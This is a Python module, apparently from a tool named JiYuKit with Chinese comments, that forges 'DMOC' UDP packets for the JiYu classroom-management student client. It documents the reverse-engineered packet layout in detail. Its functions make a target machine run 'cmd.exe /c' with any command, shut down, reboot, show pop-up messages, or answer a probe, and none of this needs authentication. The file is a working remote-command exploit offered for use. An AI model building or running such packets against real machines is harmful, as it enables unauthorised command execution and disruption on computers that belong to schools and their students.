"""JiYuKit 原创实现的极域 DMOC 报文编解码。

本模块完全独立编写，不含任何第三方工程的代码或抓包数据。
报文结构由对极域学生端 1.09.0.000（StudentMain.exe / LibBaseTrans.dll）
的静态分析得出：

  传输头（28 字节）
    +0x00  char[4]   "DMOC"              魔数，CCommandPacketHandler::GetPacketMagic 返回 0x434F4D44
    +0x04  uint32    0x00010000          协议版本
    +0x08  uint32    bodyLen + 13        头部之后的声明长度
    +0x0C  GUID16                        事务标识，学生端原样回显，不参与分发
    +0x1C  uint32    0x00004E20          固定常量
    +0x20  uint32    目标 IPv4            以 192.168.80.129 -> 0x8150A8C0 的形式存放
    +0x24  uint32    bodyLen             命令体长度
  命令体
    +0x00  uint32    bodyLen             与头部 0x24 相同
    +0x04  uint32    缓冲上限            本实现自行取 512 / 2048
    +0x08  uint32    0
    +0x0C  uint32    命令码              5 / 15 / 0x10000013 / 0x10000014
    ...（各命令自定义字段）

关于事务 GUID：`CCommandPacketHandler::ProcessPacket` 每收到一包都会新建一个
`CPassiveCommandTransaction`，仅把报文里的 GUID 存进对象；回包 `SendCommandRet`
再把它写回。因此 GUID 只需在一次会话内稳定，具体取值由本工具自行派生即可。

应答包（学生端回给发送方）
    +0x00 "TRMC"  +0x04 0x00010000  +0x08 4  +0x0C GUID16  +0x1C clientId，共 32 字节
"""

import ipaddress
import struct
import uuid

MAGIC = b"DMOC"
VERSION = 0x00010000
TAG_CONST = 0x00004E20
REPLY_MAGIC = b"TRMC"

CMD_MESSAGE = 0x00000005
CMD_EXECUTE = 0x0000000F
CMD_REBOOT = 0x10000013
CMD_SHUTDOWN = 0x10000014

CMD_NAMES = {
    CMD_MESSAGE: "message",
    CMD_EXECUTE: "execute",
    CMD_REBOOT: "reboot",
    CMD_SHUTDOWN: "shutdown",
}

# 本工具自有的命名空间，用于为每类命令派生固定 GUID（不取自任何抓包）
_GUID_NS = uuid.UUID("6f1d2c7a-9b3e-4d58-8a41-2c6e5f70b913")

PROGRAM_CMD = "C:\\Windows\\system32\\cmd.exe"
PROGRAM_SLOT = 512           # 程序名占位长度，参数紧接其后
MESSAGE_SLOT = 2048          # 消息文本缓冲上限

# 单包 UDP 安全上限：以太网 MTU 1500，超过就会被 IP 分片，极域按单包收会截断
MAX_UDP_PAYLOAD = 1400
# 由报文结构反算的字符上限（命令/文本都是 UTF-16，1 字符 = 2 字节）
#   execute: 40 头 + 20 + 512 + 2*(3+L) + 1 尾字节
#   message: 40 头 + 16 + 2*L + 1 尾字节
EXEC_CMD_MAX = (MAX_UDP_PAYLOAD - 579) // 2        # 410 字符
MESSAGE_TEXT_MAX = (MAX_UDP_PAYLOAD - 57) // 2     # 671 字符


def action_guid(command):
    """按命令类型派生固定的 16 字节 GUID"""
    name = CMD_NAMES.get(command, "command-%08X" % command)
    return uuid.uuid5(_GUID_NS, "dmoc/" + name).bytes_le


def ip_dword(ip):
    """IPv4 -> 报文中使用的小端 DWORD"""
    return struct.unpack("<I", ipaddress.IPv4Address(ip).packed)[0]


def _utf16(text):
    return text.encode("utf-16-le", errors="ignore")


def _seal(body):
    """写入命令体首 DWORD 的长度字段（= 命令体字节数）"""
    struct.pack_into("<I", body, 0, len(body))
    return body


def _wrap(command, target_ip, body):
    """把命令体封装成完整报文

    接收端（LibBaseTrans CCommandPacketHandler）按 +0x24 的字节数 memcpy 命令体，
    并要求报文总长 >= 该值 + 0x29，所以声明长度必须等于命令体真实字节数，
    末尾那 1 字节 NUL 只是补齐用的尾字节，不计入长度。
    """
    body = _seal(body)
    body_len = len(body)

    head = bytearray(0x28)
    head[0x00:0x04] = MAGIC
    struct.pack_into("<I", head, 0x04, VERSION)
    struct.pack_into("<I", head, 0x08, body_len + 13)
    head[0x0C:0x1C] = action_guid(command)
    struct.pack_into("<I", head, 0x1C, TAG_CONST)
    struct.pack_into("<I", head, 0x20, ip_dword(target_ip))
    struct.pack_into("<I", head, 0x24, body_len)

    return bytes(head) + bytes(body) + b"\x00"


def _fixed_utf16(text, slot):
    raw = _utf16(text)[:slot]
    return raw + b"\x00" * (slot - len(raw))


def build_message(target_ip, text):
    """课堂消息"""
    body = bytearray(struct.pack("<4I", 0, MESSAGE_SLOT, 0, CMD_MESSAGE) + _utf16(text))
    return _wrap(CMD_MESSAGE, target_ip, body)


def build_execute(target_ip, command, program=PROGRAM_CMD):
    """下发命令：<program> /c <command>"""
    body = bytearray(struct.pack("<5I", 0, PROGRAM_SLOT, 0, CMD_EXECUTE, 1))
    body += _fixed_utf16(program, PROGRAM_SLOT)
    body += _utf16("/c " + command)
    return _wrap(CMD_EXECUTE, target_ip, body)


def build_shutdown(target_ip, notice=""):
    """关机，notice 为可选的提示语"""
    body = bytearray(struct.pack("<7I", 0, PROGRAM_SLOT, 0, CMD_SHUTDOWN, CMD_EXECUTE, 1, 0))
    body += _utf16(notice)
    return _wrap(CMD_SHUTDOWN, target_ip, body)


def build_reboot(target_ip, notice=""):
    """重启，notice 为可选的提示语"""
    body = bytearray(struct.pack("<7I", 0, PROGRAM_SLOT, 0, CMD_REBOOT, CMD_EXECUTE, 1, 0))
    body += _utf16(notice)
    return _wrap(CMD_REBOOT, target_ip, body)


def build_probe(target_ip):
    """探测：空命令体。学生端会先回 TRMC 应答，再触发空事件，无实际动作。"""
    body = bytearray(struct.pack("<4I", 0, 0, 0, 0))
    return _wrap(CMD_MESSAGE, target_ip, body)


def parse_reply(data):
    """解析 TRMC 应答，返回 dict 或 None"""
    if len(data) < 0x20 or data[:4] != REPLY_MAGIC:
        return None
    version, length = struct.unpack_from("<II", data, 4)
    return {
        "version": version,
        "length": length,
        "guid": data[0x0C:0x1C].hex(),
        "client_id": struct.unpack_from("<I", data, 0x1C)[0],
    }


def describe(packet):
    """报文摘要"""
    body_len = struct.unpack_from("<I", packet, 0x24)[0]
    target = struct.unpack_from("<I", packet, 0x20)[0]
    command = struct.unpack_from("<I", packet, 0x34)[0] if len(packet) >= 0x38 else 0
    return {
        "size": len(packet),
        "declared": struct.unpack_from("<I", packet, 0x08)[0] + 0x1C,
        "body_len": body_len,
        "target": "%d.%d.%d.%d" % (target & 0xFF, (target >> 8) & 0xFF,
                                  (target >> 16) & 0xFF, (target >> 24) & 0xFF),
        "command": "0x%08X" % command,
    }


if __name__ == "__main__":
    for name, fn in (("probe", build_probe), ("message", build_message),
                     ("execute", build_execute), ("shutdown", build_shutdown),
                     ("reboot", build_reboot)):
        args = ("192.168.1.10",) if name in ("probe", "shutdown", "reboot") else ("192.168.1.10", "demo")
        pkt = fn(*args)
        print("%-9s %s" % (name, describe(pkt)))
